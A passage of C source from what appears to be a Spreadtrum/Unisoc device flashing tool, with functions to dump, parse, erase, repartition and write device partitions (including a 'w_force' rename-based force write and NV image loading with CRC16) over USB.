		char *dot = strrchr(name_tmp, '1');
		if (dot != NULL) *dot = '2';
		name = name_tmp;
		start = 512;
		if (len > 512)
			len -= 512;
	}
	else if (strstr(name, "downloadnv") || strstr(name, "factorynv")) {
		start = 0;
		if (len > 512)
			len -= 512;
	}
	DBG_LOG("Start to read partition %s, ", name);
	DBG_LOG("type CTRL + C to cancel...\n");
	void (*old_handler)(int);
	old_handler = signal(SIGINT, signal_handler);
	isCancel = 0;

	select_partition(io, name, start + len, mode64, BSL_CMD_READ_START);
	if (send_and_check(io)) {
		encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
		send_and_check(io);
		return 0;
	}

	FILE *fo = my_fopen(fn, "wb");
	if (!fo) ERR_EXIT("fopen(dump) failed\n");

	unsigned long long time_start = GetTickCount64();
	for (offset = start; (n64 = start + len - offset); ) {
		uint32_t *data = (uint32_t *)io->temp_buf;
		n = (uint32_t)(n64 > step ? step : n64);
		if (isCancel) break;
		WRITE32_LE(data, n);
		WRITE32_LE(data + 1, offset);
		t32 = offset >> 32;
		WRITE32_LE(data + 2, t32);

		encode_msg_nocpy(io, BSL_CMD_READ_MIDST, mode64 ? 12 : 8);
		send_msg(io);
		ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_READ_FLASH) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			break;
		}
		nread = READ16_BE(io->raw_buf + 2);
		if (n < nread)
			ERR_EXIT("unexpected length\n");
		if (fwrite(io->raw_buf + 4, 1, nread, fo) != nread)
			ERR_EXIT("fwrite(dump) failed\n");
		if (!offset) {
			if (*(uint32_t *)(io->raw_buf + 4) == 0x42544844) is_bsp = 1;
		}
		print_progress_bar(offset + nread - start, len, time_start);
		offset += nread;
		if (n != nread) break;

		if (fblk_size) {
			saved_size += nread;
			if (saved_size >= fblk_size) { usleep(1000000); saved_size = 0; }
		}
	}
	signal(SIGINT, old_handler);
	DBG_LOG("\nRead Part Done: %s+0x%llx, target: 0x%llx, read: 0x%llx\n",
		name, (long long)start, (long long)len,
		(long long)(offset - start));
	fclose(fo);

	encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
	send_and_check(io);
	if (is_bsp && offset <= 0xffffffff) {
		char *fix_fn = get_fix_fn(fn);
		ret = bsp_chsize(fix_fn);
		free(fix_fn);
		return ret;
	}
	return offset - start;
}

uint64_t read_pactime(spdio_t *io) {
	uint32_t n, offset = 0x81400, len = 8;
	int ret; uint32_t *data = (uint32_t *)io->temp_buf;
	unsigned long long time, unix;

	select_partition(io, "miscdata", offset + len, 0, BSL_CMD_READ_START);
	if (send_and_check(io)) {
		encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
		send_and_check(io);
		return 0;
	}

	WRITE32_LE(data, len);
	WRITE32_LE(data + 1, offset);
	encode_msg_nocpy(io, BSL_CMD_READ_MIDST, 8);
	send_msg(io);
	ret = recv_msg(io);
	if (!ret) ERR_EXIT("timeout reached\n");
	if ((ret = recv_type(io)) != BSL_REP_READ_FLASH) {
		DBG_LOG("unexpected response (0x%04x)\n", ret);
		encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
		send_and_check(io);
		return 0;
	}
	n = READ16_BE(io->raw_buf + 2);
	if (n != len) ERR_EXIT("unexpected length\n");

	time = (uint32_t)READ32_LE(io->raw_buf + 4);
	time |= (uint64_t)READ32_LE(io->raw_buf + 8) << 32;

	unix = time ? time / 10000000 - 11644473600 : 0;
	// $ date -d @unixtime
	DBG_LOG("pactime = 0x%llx (unix = %llu)\n", time, unix);

	encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
	send_and_check(io);
	return time;
}

int scan_xml_partitions(spdio_t *io, const char *fn, uint8_t *buf, size_t buf_size) {
	const char *part1 = "Partitions>";
	char *src, *p; size_t fsize = 0;
	int part1_len = strlen(part1), found = 0, stage = 0;
	if (io->ptable == NULL) io->ptable = malloc(128 * sizeof(partition_t));
	if (io->ptable == NULL) ERR_EXIT("malloc failed\n");
	src = (char *)loadfile(fn, &fsize, 1);
	if (!src) ERR_EXIT("loadfile failed\n");
	src[fsize] = 0;
	p = src;
	for (;;) {
		int i, a = *p++, n; char c; long long size;
		if (a == ' ' || a == '\t' || a == '\n' || a == '\r') continue;
		if (a != '<') {
			if (!a) break;
			if (stage != 1) continue;
			ERR_EXIT("xml: unexpected symbol\n");
		}
		if (!memcmp(p, "!--", 3)) {
			p = strstr(p + 3, "--");
			if (!p || !((p[-1] - '!') | (p[-2] - '<')) || p[2] != '>')
				ERR_EXIT("xml: unexpected syntax\n");
			p += 3;
			continue;
		}
		if (stage != 1) {
			stage += !memcmp(p, part1, part1_len);
			if (stage > 2)
				ERR_EXIT("xml: more than one partition lists\n");
			p = strchr(p, '>');
			if (!p) ERR_EXIT("xml: unexpected syntax\n");
			p++;
			continue;
		}
		if (*p == '/' && !memcmp(p + 1, part1, part1_len)) {
			p = p + 1 + part1_len;
			stage++;
			continue;
		}
		i = sscanf(p, "Partition id=\"%35[^\"]\" size=\"%lli\"/%n%c", (*(io->ptable + found)).name, &size, &n, &c);
		if (i != 3 || c != '>')
			ERR_EXIT("xml: unexpected syntax\n");
		p += n + 1;
		if (buf_size < 0x4c)
			ERR_EXIT("xml: too many partitions\n");
		buf_size -= 0x4c;
		memset(buf, 0, 36 * 2);
		for (i = 0; (a = (*(io->ptable + found)).name[i]); i++) buf[i * 2] = a;
		if (!i) ERR_EXIT("empty partition name\n");
		WRITE32_LE(buf + 0x48, size);
		buf += 0x4c;
		DBG_LOG("[%d] %s, %d\n", found + 1, (*(io->ptable + found)).name, (int)size);
		(*(io->ptable + found)).size = size << 20;
		found++;
	}
	io->part_count = found;
	if (p - 1 != src + fsize) ERR_EXIT("xml: zero byte");
	if (stage != 2) ERR_EXIT("xml: unexpected syntax\n");
	free(src);
	return found;
}

/* w_force replaced X_a  -> right neighbour is X_b
 * w_force replaced X_b  -> left neighbour is X_a
 * if the original name cannot be determined, print a hint instead. */
static void w_force_repair_prev(partition_t *ptable, int i) {
	const char *left, *right;
	size_t llen, rlen;
	char cand[2][36] = { { 0 },{ 0 } };
	int n = 0;
	left = i > 1 ? ptable[i - 2].name : NULL;
	right = ptable[i].name;
	llen = left ? strlen(left) : 0;
	rlen = strlen(right);
	if (rlen > 2 && !strcmp(right + rlen - 2, "_b"))
		snprintf(cand[n++], sizeof(cand[0]), "%.*s_a", (int)(rlen - 2), right);
	if (left && llen > 2 && !strcmp(left + llen - 2, "_a"))
		snprintf(cand[n++], sizeof(cand[0]), "%.*s_b", (int)(llen - 2), left);
	if (n == 0 || (n == 2 && strcmp(cand[0], cand[1]))) { //no neighbour or ambiguous
		DBG_LOG("w_force self-repair: cannot determine original name at partition #%u, fix it manually (e.g. repartition with a saved partition.xml)\n", i - 1);
		return;
	}
	DBG_LOG("w_force self-repair: \"w_force\" -> \"%s\"\n", cand[0]);
	strcpy(ptable[i - 1].name, cand[0]);
	w_force_repart = 1; //table repaired in-memory, needs REPARTITION to commit
}

#define SECTOR_SIZE 512
#define MAX_SECTORS 32

extern int selected_ab;
int gpt_info(partition_t *ptable, const char *fn_xml, int *part_count_ptr) {
	FILE *fp = my_fopen("pgpt", "rb");
	if (fp == NULL) {
		return -1;
	}
	efi_header header;
	int bytes_read;
	uint8_t buffer[SECTOR_SIZE];
	int sector_index = 0;
	int found = 0;

	while (sector_index < MAX_SECTORS) {
		bytes_read = fread(buffer, 1, SECTOR_SIZE, fp);
		if (bytes_read != SECTOR_SIZE) {
			fclose(fp);
			return -1;
		}
		if (memcmp(buffer, "EFI PART", 8) == 0) {
			memcpy(&header, buffer, sizeof(header));
			found = 1;
			break;
		}
		sector_index++;
	}

	if (found == 0) {
		fclose(fp);
		return -1;
	}
	else if (!Da_Info.dwStorageType) {
		if (sector_index == 1) Da_Info.dwStorageType = 0x102;
		else Da_Info.dwStorageType = 0x103;
	}
	int real_SECTOR_SIZE = SECTOR_SIZE * sector_index;
	efi_entry *entries = malloc(header.number_of_partition_entries * sizeof(efi_entry));
	if (entries == NULL) {
		fclose(fp);
		return -1;
	}
	fseek(fp, (long)header.partition_entry_lba * real_SECTOR_SIZE, SEEK_SET);
	bytes_read = fread(entries, 1, header.number_of_partition_entries * sizeof(efi_entry), fp);
	if (bytes_read != (int)(header.number_of_partition_entries * sizeof(efi_entry)))
		DBG_LOG("only read %d/%d\n", bytes_read, (int)(header.number_of_partition_entries * sizeof(efi_entry)));
	FILE *fo = NULL;
	if (strcmp(fn_xml, "-")) {
		char *ch;
		if ((ch = strrchr(fn_xml, '/'))) fo = fopen(fn_xml, "wb");
		else if ((ch = strrchr(fn_xml, '\\'))) fo = fopen(fn_xml, "wb");
		else fo = my_fopen(fn_xml, "wb");
		if (!fo) ERR_EXIT("fopen failed\n");
		fprintf(fo, "<Partitions>\n");
	}
	int n = 0;
	for (int i = 0; i < header.number_of_partition_entries; i++) {
		efi_entry entry = *(entries + i);
		if (entry.starting_lba == 0 && entry.ending_lba == 0) {
			n = i;
			break;
		}
	}
	DBG_LOG("  0 %36s     256KB\n", "splloader");
	for (int i = 0; i < n; i++) {
		efi_entry entry = *(entries + i);
		copy_from_wstr((*(ptable + i)).name, 36, (uint16_t *)entry.partition_name);
		uint64_t lba_count = entry.ending_lba - entry.starting_lba + 1;
		(*(ptable + i)).size = lba_count * real_SECTOR_SIZE;
		DBG_LOG("%3d %36s %7lldMB\n", i + 1, (*(ptable + i)).name, ((*(ptable + i)).size >> 20));
		if (fo) {
			fprintf(fo, "    <Partition id=\"%s\" size=\"", (*(ptable + i)).name);
			if (i + 1 == n) fprintf(fo, "0x%x\"/>\n", ~0);
			else fprintf(fo, "%lld\"/>\n", ((*(ptable + i)).size >> 20));
		}
		if (!selected_ab) {
			size_t namelen = strlen((*(ptable + i)).name);
			if (namelen > 2 && 0 == strcmp((*(ptable + i)).name + namelen - 2, "_a")) selected_ab = 1;
		}
		if (i > 0 && !strcmp((*(ptable + i - 1)).name, "w_force"))
			w_force_repair_prev(ptable, i);
	}
	if (fo) {
		fprintf(fo, "</Partitions>");
		fclose(fo);
	}
	free(entries);
	fclose(fp);
	*part_count_ptr = n;
	DBG_LOG("standard gpt table dumped successfully\n");
	return 0;
}

extern int gpt_failed;
partition_t *partition_list(spdio_t *io, const char *fn, int *part_count_ptr) {
	long size;
	unsigned i, n = 0;
	int ret; FILE *fo = NULL; uint8_t *p;
	partition_t *ptable = malloc(128 * sizeof(partition_t));
	if (ptable == NULL) return NULL;

	DBG_LOG("Reading Partition List\n");
	if (selected_ab < 0) select_ab(io);
	int verbose = io->verbose;
	io->verbose = 0;
	size = dump_partition(io, "user_partition", 0, 32 * 1024, "pgpt", 4096);
	io->verbose = verbose;
	if (32 * 1024 == size)
		gpt_failed = gpt_info(ptable, fn, part_count_ptr);
	if (gpt_failed) {
		remove("pgpt");
		encode_msg_nocpy(io, BSL_CMD_READ_PARTITION, 0);
		send_msg(io);
		ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_READ_PARTITION) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			gpt_failed = -1;
			free(ptable);
			return NULL;
		}
		size = READ16_BE(io->raw_buf + 2);
		if (size % 0x4c) {
			DBG_LOG("not divisible by struct size (0x%04lx)\n", size);
			gpt_failed = -1;
			free(ptable);
			return NULL;
		}
		FILE *fpkt = my_fopen("sprdpart", "wb");
		if (!fpkt) ERR_EXIT("fopen failed\n");
		fwrite(io->raw_buf + 4, 1, size, fpkt);
		fclose(fpkt);
		n = size / 0x4c;
		if (strcmp(fn, "-")) {
			char *ch;
			if ((ch = strrchr(fn, '/'))) fo = fopen(fn, "wb");
			else if ((ch = strrchr(fn, '\\'))) fo = fopen(fn, "wb");
			else fo = my_fopen(fn, "wb");
			if (!fo) ERR_EXIT("fopen failed\n");
			fprintf(fo, "<Partitions>\n");
		}
		int divisor = 10;
		DBG_LOG("detecting sector size\n");
		p = io->raw_buf + 4;
		for (i = 0; i < n; i++, p += 0x4c) {
			size = READ32_LE(p + 0x48);
			while (!(size >> divisor)) divisor--;
		}
		if (!Da_Info.dwStorageType) {
			if (divisor == 10) Da_Info.dwStorageType = 0x102;
			else Da_Info.dwStorageType = 0x103;
		}
		p = io->raw_buf + 4;
		DBG_LOG("  0 %36s     256KB\n", "splloader");
		for (i = 0; i < n; i++, p += 0x4c) {
			ret = copy_from_wstr((*(ptable + i)).name, 36, (uint16_t *)p);
			if (ret) ERR_EXIT("bad partition name\n");
			size = READ32_LE(p + 0x48);
			(*(ptable + i)).size = (long long)size << (20 - divisor);
			DBG_LOG("%3d %36s %7lldMB\n", i + 1, (*(ptable + i)).name, ((*(ptable + i)).size >> 20));
			if (fo) {
				fprintf(fo, "    <Partition id=\"%s\" size=\"", (*(ptable + i)).name);
				if (i + 1 == n) fprintf(fo, "0x%x\"/>\n", ~0);
				else fprintf(fo, "%lld\"/>\n", ((*(ptable + i)).size >> 20));
			}
			if (!selected_ab) {
				size_t namelen = strlen((*(ptable + i)).name);
				if (namelen > 2 && 0 == strcmp((*(ptable + i)).name + namelen - 2, "_a")) selected_ab = 1;
			}
			if (i > 0 && !strcmp((*(ptable + i - 1)).name, "w_force"))
				w_force_repair_prev(ptable, (int)i);
		}
		if (fo) {
			fprintf(fo, "</Partitions>\n");
			fclose(fo);
		}
		*part_count_ptr = n;
		DBG_LOG("sprd partition list packet dumped successfully\n");
		gpt_failed = 0;
	}
	if (*part_count_ptr) {
		DBG_LOG("Total number of partitions: %d\n", *part_count_ptr);
		if (Da_Info.dwStorageType == 0x102) DBG_LOG("Storage is emmc\n");
		else if (Da_Info.dwStorageType == 0x103) DBG_LOG("Storage is ufs\n");
		return ptable;
	}
	else {
		gpt_failed = -1;
		free(ptable);
		return NULL;
	}
}

void repartition(spdio_t *io, const char *fn) {
	uint8_t *buf = io->temp_buf;
	int n = scan_xml_partitions(io, fn, buf, 0xffff);
	// print_mem(stderr, io->temp_buf, n * 0x4c);
	encode_msg_nocpy(io, BSL_CMD_REPARTITION, n * 0x4c);
	if (send_and_check(io)) g_w_force = 0;
	else gpt_failed = 0;
}

void erase_partition(spdio_t *io, const char *name) {
	int timeout0 = io->timeout;
	char name0[36];
	if (!strcmp(name, "userdata")) {
		char *miscbuf = calloc(0x800, 1);
		if (!miscbuf) ERR_EXIT("malloc failed\n");
		strcpy(miscbuf, "boot-recovery");
		strcpy(miscbuf + 0x40, "recovery\n--wipe_data\n");
		w_mem_to_part_offset(io, "misc", 0, (uint8_t *)miscbuf, 0x800, 0x1000);
		free(miscbuf);
		select_partition(io, "persist", 0, 0, BSL_CMD_ERASE_FLASH);
		strcpy(name0, "persist");
	}
	else if (!strcmp(name, "all")) {
		io->timeout = 100000;
		select_partition(io, "erase_all", 0xffffffff, 0, BSL_CMD_ERASE_FLASH);
		strcpy(name0, "erase_all");
	}
	else {
		select_partition(io, name, 0, 0, BSL_CMD_ERASE_FLASH);
		strcpy(name0, name);
	}
	if (!send_and_check(io)) DBG_LOG("Erase Part Done: %s\n", name0);
	io->timeout = timeout0;
}

// fn must be full
void load_partition(spdio_t *io, const char *name,
	const char *fn, unsigned step) {
	uint64_t offset, len, n64;
	unsigned mode64, n, step0 = step; int ret;
	FILE *fi;

	if (strstr(name, "runtimenv")) { erase_partition(io, name); return; }
	if (strstr(name, "calinv") || strstr(name, "factorynv")) { return; } //skip calinv and factorynv

	fi = fopen(fn, "rb");
	if (!fi) ERR_EXIT("fopen(load) failed\n");

	uint8_t header[4], is_simg = 0;
	if (fread(header, 1, 4, fi) != 4)
		ERR_EXIT("fread(load) failed\n");
	if (0xED26FF3A == *(uint32_t *)header) is_simg = 1;
	fseeko(fi, 0, SEEK_END);
	len = ftello(fi);
	fseek(fi, 0, SEEK_SET);
	DBG_LOG("file size : 0x%llx\n", (long long)len);
	DBG_LOG("Start to write partition %s, ", name);
	DBG_LOG("type CTRL + C to cancel...\n");
	void (*old_handler)(int);
	old_handler = signal(SIGINT, signal_handler);
	isCancel = 0;

	mode64 = len >> 32;
	select_partition(io, name, len, mode64, BSL_CMD_START_DATA);
	if (send_and_check(io)) { fclose(fi); return; }

	unsigned long long time_start = GetTickCount64();
	if (Da_Info.bSupportRawData) {
		if (Da_Info.bSupportRawData > 1) {
			encode_msg_nocpy(io, BSL_CMD_MIDST_RAW_START2, 0);
			if (send_and_check(io)) { Da_Info.bSupportRawData = 0; goto fallback_load; }
		}
		step = Da_Info.dwFlushSize << 10;
		uint8_t *rawbuf = (uint8_t *)malloc(step + 1);
		if (!rawbuf) ERR_EXIT("malloc failed\n");

		for (offset = 0; (n64 = len - offset); offset += n) {
			n = (unsigned)(n64 > step ? step : n64);
			if (isCancel) break;
			if (Da_Info.bSupportRawData == 1) {
				uint32_t *data = (uint32_t *)io->temp_buf;
				uint32_t t32 = offset >> 32;
				WRITE32_LE(data, offset);
				WRITE32_LE(data + 1, t32);
				WRITE32_LE(data + 2, n);
				encode_msg_nocpy(io, BSL_CMD_MIDST_RAW_START, 12);
				if (send_and_check(io)) {
					if (offset) break;
					else { free(rawbuf); step = step0; Da_Info.bSupportRawData = 0; goto fallback_load; }
				}
			}
			if (fread(rawbuf, 1, n, fi) != n)
				ERR_EXIT("fread(load) failed\n");
#if USE_LIBUSB
			int err = libusb_bulk_transfer(io->dev_handle, io->endp_out, rawbuf, n, &ret, io->timeout); //libusb will fail with rawbuf
			if (err < 0) ERR_EXIT("usb_send failed : %s\n", libusb_error_name(err));
			if (!(n % io->endp_out_blk)) {
				int dummy;
				libusb_bulk_transfer(io->dev_handle, io->endp_out, NULL, 0, &dummy, io->timeout);
			}
#else
			ret = call_Write(io->handle, rawbuf, n);
#endif
			if (io->verbose >= 1) DBG_LOG("send (%d)\n", n);
			if (ret != (int)n)
				ERR_EXIT("usb_send failed (%d / %d)\n", ret, n);
			if (is_simg) ret = recv_msg_timeout(io, 100000);
			else ret = recv_msg_timeout(io, 15000);
			if (!ret) {
				if (n == n64) ERR_EXIT("signature verification of \"%s\" failed or timeout reached\n", name);
				else ERR_EXIT("timeout reached\n");
			}
			if ((ret = recv_type(io)) != BSL_REP_ACK) {
				DBG_LOG("unexpected response (0x%04x)\n", ret);
				break;
			}
			print_progress_bar(offset + n, len, time_start);
		}
		free(rawbuf);
	}
	else {
fallback_load:
		for (offset = 0; (n64 = len - offset); offset += n) {
			n = (unsigned)(n64 > step ? step : n64);
			if (isCancel) break;
			if (fread(io->temp_buf, 1, n, fi) != n)
				ERR_EXIT("fread(load) failed\n");
			encode_msg_nocpy(io, BSL_CMD_MIDST_DATA, n);
			send_msg(io);
			if (is_simg) ret = recv_msg_timeout(io, 100000);
			else ret = recv_msg_timeout(io, 15000);
			if (!ret) {
				if (n == n64) ERR_EXIT("signature verification of \"%s\" failed or timeout reached\n", name);
				else ERR_EXIT("timeout reached\n");
			}
			if ((ret = recv_type(io)) != BSL_REP_ACK) {
				DBG_LOG("unexpected response (0x%04x)\n", ret);
				break;
			}
			print_progress_bar(offset + n, len, time_start);
		}
	}
	fclose(fi);
	signal(SIGINT, old_handler);
	encode_msg_nocpy(io, BSL_CMD_END_DATA, 0);
	if (!send_and_check(io)) DBG_LOG("\nWrite Part Done: %s, target: 0x%llx, written: 0x%llx\n",
		name, (long long)len, (long long)offset);
}

// fn must be full
void load_partition_force(spdio_t *io, const int id, const char *fn, unsigned step) {
	int i, j; char a;
	uint8_t *buf = io->temp_buf;
	char name[] = "w_force";
	const char *part_name = (*(io->ptable + id)).name;
	if (strstr(part_name, "calinv") || strstr(part_name, "factorynv")) { return; } //skip calinv and factorynv

	if (g_w_force == 1 && selected_ab > 0) {
		size_t namelen = strlen(part_name);
		int has_ab = (namelen > 2 && (0 == strcmp(part_name + namelen - 2, "_a") || 0 == strcmp(part_name + namelen - 2, "_b")));
		if (!has_ab) {
			load_partition(io, part_name, fn, step);
			return;
		}
	}
	else {
		const char *force_whitelist[] = { "system", "super", "userdata" };
		int force_whitelist_count = sizeof(force_whitelist) / sizeof(force_whitelist[0]);
		for (i = 0; i < force_whitelist_count; i++) {
			if (!strcmp(part_name, force_whitelist[i])) {
				load_partition(io, part_name, fn, step);
				return;
			}
		}
	}

	for (i = 0; i < io->part_count; i++) {
		memset(buf, 0, 36 * 2);
		if (i == id)
			for (j = 0; (a = name[j]); j++)
				buf[j * 2] = a;
		else
			for (j = 0; (a = (*(io->ptable + i)).name[j]); j++)
				buf[j * 2] = a;
		if (!j) ERR_EXIT("empty partition name\n");
		if (i + 1 == io->part_count) WRITE32_LE(buf + 0x48, ~0);
		else WRITE32_LE(buf + 0x48, (*(io->ptable + i)).size >> 20);
		buf += 0x4c;
	}
	encode_msg_nocpy(io, BSL_CMD_REPARTITION, io->part_count * 0x4c);
	if (send_and_check(io)) { g_w_force = 0; return; } //repart failed
	load_partition(io, name, fn, step);
	buf = io->temp_buf;
	for (i = 0; i < io->part_count; i++) {
		memset(buf, 0, 36 * 2);
		for (j = 0; (a = (*(io->ptable + i)).name[j]); j++)
			buf[j * 2] = a;
		if (!j) ERR_EXIT("empty partition name\n");
		if (i + 1 == io->part_count) WRITE32_LE(buf + 0x48, ~0);
		else WRITE32_LE(buf + 0x48, (*(io->ptable + i)).size >> 20);
		buf += 0x4c;
	}
	encode_msg_nocpy(io, BSL_CMD_REPARTITION, io->part_count * 0x4c);
	if (!send_and_check(io)) DBG_LOG("Force Write %s Done\n", part_name);
}

/* commit the in-memory repaired partition table back to the device */
void w_force_self_repair(spdio_t *io) {
	int i, j; char a;
	uint8_t *buf = io->temp_buf;
	for (i = 0; i < io->part_count; i++) {
		memset(buf, 0, 36 * 2);
		for (j = 0; (a = (*(io->ptable + i)).name[j]); j++)
			buf[j * 2] = a;
		if (!j) ERR_EXIT("empty partition name\n");
		if (i + 1 == io->part_count) WRITE32_LE(buf + 0x48, ~0);
		else WRITE32_LE(buf + 0x48, (*(io->ptable + i)).size >> 20);
		buf += 0x4c;
	}
	encode_msg_nocpy(io, BSL_CMD_REPARTITION, io->part_count * 0x4c);
	if (send_and_check(io)) {
		DBG_LOG("w_force self-repair: repartition failed, device still has \"w_force\" partition, fix it manually\n");
		return; //keep the flag so it can be retried
	}
	w_force_repart = 0;
	DBG_LOG("w_force self-repair: repaired partition table written back\n");
}

unsigned short const crc16_table[256] = {
	0x0000, 0xC0C1, 0xC181, 0x0140, 0xC301, 0x03C0, 0x0280, 0xC241,
	0xC601, 0x06C0, 0x0780, 0xC741, 0x0500, 0xC5C1, 0xC481, 0x0440,
	0xCC01, 0x0CC0, 0x0D80, 0xCD41, 0x0F00, 0xCFC1, 0xCE81, 0x0E40,
	0x0A00, 0xCAC1, 0xCB81, 0x0B40, 0xC901, 0x09C0, 0x0880, 0xC841,
	0xD801, 0x18C0, 0x1980, 0xD941, 0x1B00, 0xDBC1, 0xDA81, 0x1A40,
	0x1E00, 0xDEC1, 0xDF81, 0x1F40, 0xDD01, 0x1DC0, 0x1C80, 0xDC41,
	0x1400, 0xD4C1, 0xD581, 0x1540, 0xD701, 0x17C0, 0x1680, 0xD641,
	0xD201, 0x12C0, 0x1380, 0xD341, 0x1100, 0xD1C1, 0xD081, 0x1040,
	0xF001, 0x30C0, 0x3180, 0xF141, 0x3300, 0xF3C1, 0xF281, 0x3240,
	0x3600, 0xF6C1, 0xF781, 0x3740, 0xF501, 0x35C0, 0x3480, 0xF441,
	0x3C00, 0xFCC1, 0xFD81, 0x3D40, 0xFF01, 0x3FC0, 0x3E80, 0xFE41,
	0xFA01, 0x3AC0, 0x3B80, 0xFB41, 0x3900, 0xF9C1, 0xF881, 0x3840,
	0x2800, 0xE8C1, 0xE981, 0x2940, 0xEB01, 0x2BC0, 0x2A80, 0xEA41,
	0xEE01, 0x2EC0, 0x2F80, 0xEF41, 0x2D00, 0xEDC1, 0xEC81, 0x2C40,
	0xE401, 0x24C0, 0x2580, 0xE541, 0x2700, 0xE7C1, 0xE681, 0x2640,
	0x2200, 0xE2C1, 0xE381, 0x2340, 0xE101, 0x21C0, 0x2080, 0xE041,
	0xA001, 0x60C0, 0x6180, 0xA141, 0x6300, 0xA3C1, 0xA281, 0x6240,
	0x6600, 0xA6C1, 0xA781, 0x6740, 0xA501, 0x65C0, 0x6480, 0xA441,
	0x6C00, 0xACC1, 0xAD81, 0x6D40, 0xAF01, 0x6FC0, 0x6E80, 0xAE41,
	0xAA01, 0x6AC0, 0x6B80, 0xAB41, 0x6900, 0xA9C1, 0xA881, 0x6840,
	0x7800, 0xB8C1, 0xB981, 0x7940, 0xBB01, 0x7BC0, 0x7A80, 0xBA41,
	0xBE01, 0x7EC0, 0x7F80, 0xBF41, 0x7D00, 0xBDC1, 0xBC81, 0x7C40,
	0xB401, 0x74C0, 0x7580, 0xB541, 0x7700, 0xB7C1, 0xB681, 0x7640,
	0x7200, 0xB2C1, 0xB381, 0x7340, 0xB101, 0x71C0, 0x7080, 0xB041,
	0x5000, 0x90C1, 0x9181, 0x5140, 0x9301, 0x53C0, 0x5280, 0x9241,
	0x9601, 0x56C0, 0x5780, 0x9741, 0x5500, 0x95C1, 0x9481, 0x5440,
	0x9C01, 0x5CC0, 0x5D80, 0x9D41, 0x5F00, 0x9FC1, 0x9E81, 0x5E40,
	0x5A00, 0x9AC1, 0x9B81, 0x5B40, 0x9901, 0x59C0, 0x5880, 0x9841,
	0x8801, 0x48C0, 0x4980, 0x8941, 0x4B00, 0x8BC1, 0x8A81, 0x4A40,
	0x4E00, 0x8EC1, 0x8F81, 0x4F40, 0x8D01, 0x4DC0, 0x4C80, 0x8C41,
	0x4400, 0x84C1, 0x8581, 0x4540, 0x8701, 0x47C0, 0x4680, 0x8641,
	0x8201, 0x42C0, 0x4380, 0x8341, 0x4100, 0x81C1, 0x8081, 0x4040
};

unsigned short crc16(unsigned short crc, unsigned char const *buffer, unsigned int len) {
	while (len--)
		crc = (unsigned short)((crc >> 8) ^ (crc16_table[(crc ^ (*buffer++)) & 0xff]));
	return crc;
}

void load_nv_partition(spdio_t *io, const char *name,
	const char *fn, unsigned step) {
	size_t offset, rsz;
	unsigned n; int ret;
	size_t len = 0, olen = 0;
	uint8_t *mem;
	uint16_t crc = 0;
	uint32_t cs = 0;

	mem = loadfile(fn, &olen, 0);
	if (!mem) ERR_EXIT("loadfile(\"%s\") failed\n", fn);

	uint8_t *mem0 = mem;
	if (*(uint32_t *)mem == 0x4e56) {
		mem += 0x200;
		olen -= 0x200;
	}
	len = sizeof(uint32_t);

	while (len + 4 < olen) {
		uint16_t tmp[2];
		memcpy(tmp, mem + len, sizeof(tmp));
		if (tmp[1] == 0 || len + tmp[1] > olen) {
			DBG_LOG("broken NV file at id %x!\n", tmp[0]);
			break;
		}
		len += sizeof(tmp) + tmp[1];
		len = (len + 3) & 0xFFFFFFFC;

		if (*(uint16_t *)(mem + len) == 0xffff) {
			len += 8;
			break;
		}
	}
	crc = crc16(crc, mem + 2, len - 2);
	WRITE16_BE(mem, crc);
	for (offset = 0; offset < len; offset++) cs += mem[offset];
	DBG_LOG("file size : 0x%zx\n", len);

	struct pkt {
		uint16_t name[36];
		uint32_t size, cs;
	} *pkt_ptr;
	pkt_ptr = (struct pkt *)io->temp_buf;
	ret = copy_to_wstr(pkt_ptr->name, 36, name);
	if (ret) ERR_EXIT("name too long\n");
	WRITE32_LE(&pkt_ptr->size, len);
	WRITE32_LE(&pkt_ptr->cs, cs);
	encode_msg_nocpy(io, BSL_CMD_START_DATA, sizeof(struct pkt));
	if (send_and_check(io)) { free(mem0); return; }

	for (offset = 0; (rsz = len - offset); offset += n) {
		n = rsz > step ? step : rsz;
		memcpy(io->temp_buf, &mem[offset], n);
		encode_msg_nocpy(io, BSL_CMD_MIDST_DATA, n);
		send_msg(io);
		ret = recv_msg_timeout(io, 15000);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_ACK) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			break;
		}
	}
	free(mem0);
	encode_msg_nocpy(io, BSL_CMD_END_DATA, 0);
	if (!send_and_check(io)) DBG_LOG("Write NV_Part Done: %s, target: 0x%llx, written: 0x%llx\n",
		name, (long long)len, (long long)offset);
}

void find_partition_size_new(spdio_t *io, const char *name, unsigned long long *offset_ptr) {
	int ret;
	char *name_tmp = malloc(strlen(name) + 5 + 1);
	if (name_tmp == NULL) return;
	sprintf(name_tmp, "%s_size", name);
	select_partition(io, name_tmp, 0x80, 0, BSL_CMD_READ_START);
	free(name_tmp);
	if (send_and_check(io)) {
		encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
		send_and_check(io);
		return;
	}

	//uint32_t data[2] = { 0x80,0 };
	uint32_t *data = (uint32_t *)io->temp_buf;
	WRITE32_LE(data, 0x80);
	WRITE32_LE(data + 1, 0);
	encode_msg_nocpy(io, BSL_CMD_READ_MIDST, 8);
	send_msg(io);
	ret = recv_msg(io);
	if (!ret) ERR_EXIT("timeout reached\n");
	if (recv_type(io) == BSL_REP_READ_FLASH) {
		ret = sscanf((char *)(io->raw_buf + 4), "size:%*[^:]: 0x%llx", offset_ptr);
		if (ret != 1) ret = sscanf((char *)(io->raw_buf + 4), "partition %*s total size: 0x%llx", offset_ptr); // new lk
		DBG_LOG("partition_size_device: %s, 0x%llx\n", name, *offset_ptr);
	}
	encode_msg_nocpy(io, BSL_CMD_READ_END, 0);
	send_and_check(io);
}

uint64_t check_partition(spdio_t *io, const char *name, int need_size) {
	uint32_t t32; uint64_t n64;
	unsigned long long offset = 0; //uint64_t differs between platforms
	int ret, i, end = 20;
	char name_tmp[36];

	if (selected_ab > 0 && strcmp(name, "uboot") == 0) return 0;
	if (strstr(name, "fixnv")) {
